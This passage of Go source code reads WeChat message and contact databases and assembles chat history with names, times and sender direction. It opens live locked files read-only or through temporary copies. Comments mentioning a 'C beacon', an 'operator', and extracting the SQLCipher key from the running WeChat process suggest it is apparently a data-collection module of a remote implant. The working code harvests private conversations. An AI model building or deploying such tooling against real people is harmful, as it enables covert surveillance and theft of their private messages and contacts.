		// Modern layout (WeChat >= 3.9 / 4.x): MSG + Name2ID tables.
		hasNew, err := wechatHasTable(db, "MSG")
		if err != nil {
			return nil, err
		}
		if hasNew {
			return queryWeChatMSGDB(db, f, startTime, endTime, limit, contactIndex)
		}
		return nil, nil
	}

	// WeChat message table schema (typical):
	// message: MsgId, CreateTime, TalkerId, Type, Content, IsSender, MsgSource
	// contact: UserName, Alias, Remark, NickName, Type
	where := ` WHERE m.CreateTime >= ? AND m.CreateTime <= ?`
	args := []interface{}{unixMilli(startTime), unixMilli(endTime)}

	if f.Contact != "" && f.Contact != "all" {
		if hasContact {
			where += ` AND (LOWER(IFNULL(c.NickName,'')) LIKE ? ESCAPE '\' OR LOWER(IFNULL(c.Alias,'')) LIKE ? ESCAPE '\' OR LOWER(IFNULL(c.Remark,'')) LIKE ? ESCAPE '\' OR LOWER(m.TalkerId) LIKE ? ESCAPE '\')`
			args = append(args, likeArg(f.Contact), likeArg(f.Contact), likeArg(f.Contact), likeArg(f.Contact))
		} else {
			where += ` AND LOWER(m.TalkerId) LIKE ? ESCAPE '\'`
			args = append(args, likeArg(f.Contact))
		}
	}

	var query string
	if hasContact {
		query = "SELECT m.MsgId, m.CreateTime, m.TalkerId, m.Type, m.Content, m.IsSender, " +
			"IFNULL(c.NickName,''), IFNULL(c.Alias,''), IFNULL(c.Remark,'') " +
			"FROM message m LEFT JOIN contact c ON m.TalkerId = c.UserName" + where
	} else {
		query = "SELECT m.MsgId, m.CreateTime, m.TalkerId, m.Type, m.Content, m.IsSender, '', '', '' " +
			"FROM message m" + where
	}
	query += ` ORDER BY m.CreateTime DESC LIMIT ?`
	args = append(args, limit)

	rows, err := db.Query(query, args...)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var results []wechatMessage
	for rows.Next() {
		var msg wechatMessage
		var msgID, createTime int64
		var talkerID string
		var nickName, alias, remark string
		var isSender int
		if err := rows.Scan(&msgID, &createTime, &talkerID, &msg.Type, &msg.Content, &isSender, &nickName, &alias, &remark); err != nil {
			continue
		}
		msg.ContactID = talkerID
		msg.Time = time.UnixMilli(createTime).UTC().Format(time.RFC3339)
		// Sender: IsSender==1 means "me". Previously this was dropped, which
		// left the frontend's me/other filter and chat alignment broken.
		msg.Sender = "other"
		if isSender == 1 {
			msg.Sender = "me"
		}
		// Contact display: global index > per-row JOIN names > raw wxid, with
		// Remark > Alias > NickName precedence (matches the C beacon).
		msg.Contact = contactIndex[talkerID]
		if msg.Contact == "" {
			switch {
			case remark != "":
				msg.Contact = remark
			case alias != "":
				msg.Contact = alias
			case nickName != "":
				msg.Contact = nickName
			default:
				msg.Contact = talkerID
			}
		}
		results = append(results, msg)
	}
	return results, rows.Err()
}

// openWeChatDB opens a WeChat SQLite db, preferring a read-only open of the
// live file (no 64MB temp copy) and falling back to a temp copy when WeChat
// holds the db open/locked. The returned cleanup must be deferred; it closes
// the db and removes the temp copy (when one was made).
func openWeChatDB(path string) (*sql.DB, func(), error) {
	if ro := openWeChatDBReadonly(path); ro != nil {
		return ro, func() { ro.Close() }, nil
	}
	tmp, err := copyLockedDBSrc(path)
	if err != nil {
		return nil, func() {}, err
	}
	db, err := sql.Open("sqlite", tmp)
	if err != nil {
		os.Remove(tmp)
		return nil, func() {}, err
	}
	return db, func() {
		db.Close()
		os.Remove(tmp)
	}, nil
}

// openWeChatDBReadonly attempts a read-only open of the live db file. It
// returns nil (never an error) when the file cannot be opened read-only so
// callers fall back to a copy. immutable=1 lets SQLite open it read-only
// without a journal/lock; if the driver rejects the DSN we just return nil.
func openWeChatDBReadonly(path string) *sql.DB {
	abs, err := filepath.Abs(path)
	if err != nil {
		return nil
	}
	db, err := sql.Open("sqlite", "file:"+abs+"?mode=ro&immutable=1")
	if err != nil {
		return nil
	}
	if err := db.Ping(); err != nil {
		db.Close()
		return nil
	}
	return db
}

// wechatHasTable is the error-aware table probe. Table names are matched
// case-insensitively by SQLite itself.
func wechatHasTable(db *sql.DB, name string) (bool, error) {
	var n int
	if err := db.QueryRow("SELECT COUNT(*) FROM sqlite_master WHERE type='table' AND name=?", name).Scan(&n); err != nil {
		return false, err
	}
	return n > 0, nil
}

// wechatExplainDBError turns raw sqlite open/query failures into operator
// actionables. WeChat 3.x and 4.x encrypt message/contact databases with
// SQLCipher (the key lives in the running WeChat process), which surfaces as
// "file is not a database" when opened as plain SQLite.
func wechatExplainDBError(dbPath string, err error) string {
	if err == nil {
		return ""
	}
	msg := err.Error()
	if strings.Contains(msg, "not a database") {
		return fmt.Sprintf("%s: database is encrypted or unsupported (WeChat 3.x/4.x SQLCipher; extract the key from the live WeChat process): %v",
			filepath.Base(dbPath), err)
	}
	return fmt.Sprintf("%s: %v", filepath.Base(dbPath), err)
}

// queryWeChatMSGDB reads the modern message layout (WeChat >= 3.9 / 4.x):
// MSG(TalkerId, CreateTime seconds, Type, IsSender, StrTalker, StrContent)
// plus Name2ID (rowid == TalkerId) for room names. Missing optional columns
// degrade gracefully; missing core columns are a descriptive error.
func queryWeChatMSGDB(db *sql.DB, f wechatFilter, startTime, endTime time.Time, limit int, contactIndex map[string]string) ([]wechatMessage, error) {
	cols, err := wechatTableColumns(db, "MSG")
	if err != nil {
		return nil, err
	}
	required := []string{"TalkerId", "Type", "IsSender", "CreateTime"}
	var missing []string
	for _, c := range required {
		if !cols[strings.ToLower(c)] {
			missing = append(missing, c)
		}
	}
	if len(missing) > 0 {
		return nil, fmt.Errorf("MSG table has unexpected schema (missing %s)", strings.Join(missing, ", "))
	}

	hasStrTalker := cols["strtalker"]
	hasStrContent := cols["strcontent"]

	nameIdx := wechatName2IDIndex(db)

	startSec := startTime.Unix()
	endSec := endTime.Unix()
	if startTime.IsZero() {
		startSec = 0
	}
	where := ` WHERE m.CreateTime >= ? AND m.CreateTime <= ?`
	args := []interface{}{startSec, endSec}
	// NOTE: no SQL-side contact filter here. The room display name comes from
	// the Name2ID mapping resolved in Go below; filtering on StrTalker in SQL
	// would drop rows whose room name (not sender id) matches. The Go-side
	// probe after the scan covers display + room + sender id.
	selectTalker := `CAST(m.TalkerId AS TEXT)`
	selectContent := `''`
	if hasStrTalker {
		selectTalker = `m.StrTalker`
	}
	if hasStrContent {
		selectContent = `m.StrContent`
	}
	query := "SELECT m.TalkerId, m.CreateTime, " + selectTalker + ", m.Type, " + selectContent + ", m.IsSender" +
		" FROM MSG m" + where + ` ORDER BY m.CreateTime DESC LIMIT ?`
	args = append(args, limit)

	rows, err := db.Query(query, args...)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	wantContact := f.Contact != "" && f.Contact != "all"
	var results []wechatMessage
	for rows.Next() {
		var msg wechatMessage
		var talkerID int64
		var createTime int64
		var strTalker, strContent string
		var isSender int
		if err := rows.Scan(&talkerID, &createTime, &strTalker, &msg.Type, &strContent, &isSender); err != nil {
			continue
		}
		roomUser := ""
		if name, ok := nameIdx[talkerID]; ok && name != "" {
			roomUser = name
		} else if strTalker != "" {
			roomUser = strTalker
		} else {
			roomUser = strconv.FormatInt(talkerID, 10)
		}
		display := contactIndex[roomUser]
		if display == "" {
			display = roomUser
		}
		if wantContact {
			probe := strings.ToLower(display + "\x00" + roomUser + "\x00" + strTalker)
			if !strings.Contains(probe, f.Contact) {
				continue
			}
		}
		msg.ContactID = roomUser
		msg.Contact = display
		msg.Time = time.Unix(createTime, 0).UTC().Format(time.RFC3339)
		msg.Content = strContent
		msg.Sender = "other"
		if isSender == 1 {
			msg.Sender = "me"
		}
		results = append(results, msg)
	}
	return results, rows.Err()
}

// wechatTableColumns returns the lower-cased column names of a table.
func wechatTableColumns(db *sql.DB, table string) (map[string]bool, error) {
	rows, err := db.Query(fmt.Sprintf("PRAGMA table_info(%s)", table))
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	cols := make(map[string]bool)
	for rows.Next() {
		var cid int
		var name, ctype string
		var notNull, pk int
		var dflt sql.NullString
		if err := rows.Scan(&cid, &name, &ctype, &notNull, &dflt, &pk); err != nil {
			continue
		}
		cols[strings.ToLower(name)] = true
	}
	return cols, rows.Err()
}

// wechatName2IDIndex maps MSG.TalkerId (== Name2ID rowid) to room usernames.
// The single value column is named differently per version (username vs
// unknown), so it is resolved via PRAGMA instead of hard-coded.
func wechatName2IDIndex(db *sql.DB) map[int64]string {
	idx := make(map[int64]string)
	cols, err := wechatTableColumns(db, "Name2ID")
	if err != nil || len(cols) == 0 {
		return idx
	}
	var valueCol string
	// Prefer a username-like column; else take the first non-rowid column.
	rows, err := db.Query("PRAGMA table_info(Name2ID)")
	if err != nil {
		return idx
	}
	var first string
	for rows.Next() {
		var cid int
		var name, ctype string
		var notNull, pk int
		var dflt sql.NullString
		if err := rows.Scan(&cid, &name, &ctype, &notNull, &dflt, &pk); err != nil {
			continue
		}
		if first == "" {
			first = name
		}
		if strings.Contains(strings.ToLower(name), "user") || strings.Contains(strings.ToLower(name), "name") {
			valueCol = name
			break
		}
	}
	rows.Close()
	if valueCol == "" {
		valueCol = first
	}
	if valueCol == "" {
		return idx
	}
	data, err := db.Query(fmt.Sprintf("SELECT rowid, \"%s\" FROM Name2ID", strings.ReplaceAll(valueCol, `"`, `""`)))
	if err != nil {
		return idx
	}
	defer data.Close()
	for data.Next() {
		var id int64
		var name string
		if err := data.Scan(&id, &name); err != nil || name == "" {
			continue
		}
		idx[id] = name
	}
	return idx
}

// likeArg wraps s in wildcards and escapes any LIKE metacharacters it
// contains (mirroring the C beacon), so a Contact filter like "50%" or "a_b"
// cannot widen the match beyond its intent. Pairs with the ESCAPE '\'
// clauses in the query.
func likeArg(s string) string {
	r := strings.NewReplacer(`\`, `\\`, `%`, `\%`, `_`, `\_`)
	return "%" + r.Replace(s) + "%"
}

// loadContacts indexes a db's `contact` table into idx (wxid -> friendly
// name, Remark > Alias > NickName). A db without a contact table is a no-op,
// not an error.
func loadContacts(db *sql.DB, idx map[string]string) error {
	rows, err := db.Query("SELECT UserName, IFNULL(NickName,''), IFNULL(Alias,''), IFNULL(Remark,'') FROM contact")
	if err != nil {
		return err
	}
	defer rows.Close()
	for rows.Next() {
		var uname, nick, alias, remark string
		if rows.Scan(&uname, &nick, &alias, &remark) != nil {
			continue
		}
		if uname == "" {
			continue
		}
		label := remark
		if label == "" {
			label = alias
		}
		if label == "" {
			label = nick
		}
		if label != "" {
			idx[uname] = label
		}
	}
	return rows.Err()
}

func parseWeChatRange(f wechatFilter) (time.Time, time.Time) {
	var startTime, endTime time.Time
	if f.StartTime != "" {
		if t, err := time.Parse(time.RFC3339, f.StartTime); err == nil {
			startTime = t
		}
	}
	// An empty end time means "up to now". Without this default, the SQL
	// upper bound would be zero and legitimate history would be filtered out.
	if f.EndTime != "" {
		if t, err := time.Parse(time.RFC3339, f.EndTime); err == nil {
			endTime = t
		}
	}
	if endTime.IsZero() {
		endTime = time.Now().UTC()
	}
	return startTime, endTime
}

func unixMilli(t time.Time) int64 {
	if t.IsZero() {
		return 0
	}
	return t.UnixMilli()
}
